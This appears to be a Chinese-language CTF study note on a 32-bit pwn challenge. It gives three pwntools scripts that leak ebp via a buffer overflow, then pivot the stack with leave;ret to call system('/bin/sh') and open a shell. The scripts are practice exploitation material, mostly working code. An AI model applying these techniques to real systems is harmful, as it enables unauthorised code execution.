

# 解析

![Pasted image 20260808103828.png](<../content/binary/pwn新学习方案知识库/图片/Pasted image 20260808103828.png>)


# 栈迁移

## V1，不能跑通

```python
from pwn import *
context.log_level='debug'
context.arch='i386'

# p=remote("dbf164985605d33c56a79e86.tcp-ctf2.dasctf.com", 9999, ssl=True)
p=process('./d')
e=ELF('./d')

p.recvuntil(b"Welcome, my friend. What's your name?")
payload=b'a'*0x20+b'b'*8
p.sendline(payload)
p.recvuntil(b'b'*8)
ebp=u32(p.recv(4))
print(hex(ebp))
p.recv()

system=e.plt['system']
print(hex(system))
leave=0x08048562
payload=b'cccc'+p32(system)+p32(0xdeadbeaf)+p32(ebp-0x28)+b'/bin/sh\x00'
payload=payload.ljust(0x28,b'\x00')
payload+=p32(ebp-0x38)+p32(leave)
p.sendline(payload)

p.interactive()

```

## V2，能跑通(sendline可能污染了返回值，所以ebp没返回对)

```python
from pwn import *
context.log_level='debug'
context.arch='i386'

# p=remote("dbf164985605d33c56a79e86.tcp-ctf2.dasctf.com", 9999, ssl=True)
p=process('./d')
e=ELF('./d')

p.recvuntil(b"Welcome, my friend. What's your name?")
payload=b'a'*0x20+b'b'*8
p.send(payload)
p.recvuntil(b'b'*8)
ebp=u32(p.recv(4))
print(hex(ebp))
p.recv()

system=e.plt['system']
print(hex(system))
leave=0x08048562
payload=b'cccc'+p32(system)+p32(0xdead)+p32(ebp-0x28)+b'/bin/sh\x00'
payload=payload.ljust(0x28,b'p')
payload+=p32(ebp-0x38)+p32(leave)
p.sendline(payload)

p.interactive()

```


# 栈劫持

```python
from pwn import *
context.log_level='debug'
context.arch='i386'

# p=remote("dbf164985605d33c56a79e86.tcp-ctf2.dasctf.com", 9999, ssl=True)
p=process('./d')
e=ELF('./d')

sys_addr = 0x8048400
leave_ret = 0x080484b8
payload = 'a' * 0x27 + 'p'
p.send(payload)
p.recvuntil('p')
ebp = u32(p.recv(4))
print(hex(ebp))
payload = (b'this'+p32(sys_addr)+b'aaaa'+p32(ebp-0x28)+b'/bin/sh\x00').ljust(0x28,b'p')+p32(ebp-0x38) + p32(leave_ret)
                                      #指向'/bin/sh' 								#指向this,也就是我们栈劫持的地方
p.send(payload)
p.interactive()

```